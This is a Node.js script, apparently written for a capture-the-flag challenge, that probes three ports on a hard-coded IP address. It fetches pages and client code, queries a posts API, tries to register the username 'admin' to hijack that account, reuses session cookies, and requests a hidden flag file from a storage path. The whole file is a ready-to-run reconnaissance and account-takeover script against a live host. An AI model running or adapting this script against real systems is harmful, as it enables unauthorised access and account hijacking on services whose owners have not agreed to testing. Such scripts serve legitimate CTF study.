import http from 'node:http';

const HOST = '110.42.47.164';

function call(port, path, { method = 'GET', body = null, sid = null, headers = {} } = {}) {
  return new Promise((resolve) => {
    const h = { ...headers };
    if (body) { h['Content-Type'] = 'application/json'; h['Content-Length'] = Buffer.byteLength(body); }
    if (sid) h['Cookie'] = 'sid=' + sid;
    const r = http.request({ host: HOST, port, path, method, headers: h, timeout: 5000 }, (res) => {
      let d = '';
      res.setEncoding('utf8');
      res.on('data', (c) => (d += c));
      res.on('end', () => resolve({ status: res.statusCode, text: d, headers: res.headers }));
    });
    r.on('timeout', () => { r.destroy(); resolve({ status: 'timeout', text: '', headers: {} }); });
    r.on('error', (e) => resolve({ status: 'err:' + e.code, text: '', headers: {} }));
    if (body) r.write(body);
    r.end();
  });
}

const PORTS = [32072, 32073, 32074];

for (const port of PORTS) {
  console.log(`\n########## port ${port} ##########`);
  const idx = await call(port, '/');
  const title = /<title>(.*?)<\/title>/i.exec(idx.text);
  console.log('  / title:', title ? title[1] : '(none)', '| len', idx.text.length);

  const app = await call(port, '/app.js');
  console.log('  /app.js:', app.status, 'len', app.text.length);

  const p1 = await call(port, '/api/posts?page_id=MjAyNg');
  console.log('  posts 2026:', p1.status, p1.text.slice(0, 90).replace(/\n/g, ' '));

  const reg = await call(port, '/api/register', { method: 'POST', body: JSON.stringify({ username: 'probeinst', password: 'Passw0rd!' }) });
  console.log('  register probeinst:', reg.status, reg.text.slice(0, 80));

  const regAdmin = await call(port, '/api/register', { method: 'POST', body: JSON.stringify({ username: 'admin', password: 'Passw0rd!' }) });
  console.log('  register admin:', regAdmin.status, regAdmin.text.slice(0, 80));

  const regAdmin2 = await call(port, '/api/register', { method: 'POST', body: JSON.stringify({ username: 'zz' + Math.random().toString(36).slice(2, 8), password: 'p' }) });
  const sc = regAdmin2.headers['set-cookie'];
  const m = /sid=([0-9a-f]{32})/.exec(sc || '');
  if (m) {
    const me = await call(port, '/api/me', { sid: m[1] });
    console.log('  /api/me:', me.status, me.text.slice(0, 80));
  }

  const cos = await call(port, '/cos/blog-assets-1250000000/flag-part2.txt');
  console.log('  /cos:', cos.status, cos.text.replace(/\s+/g, ' ').slice(0, 120));
}
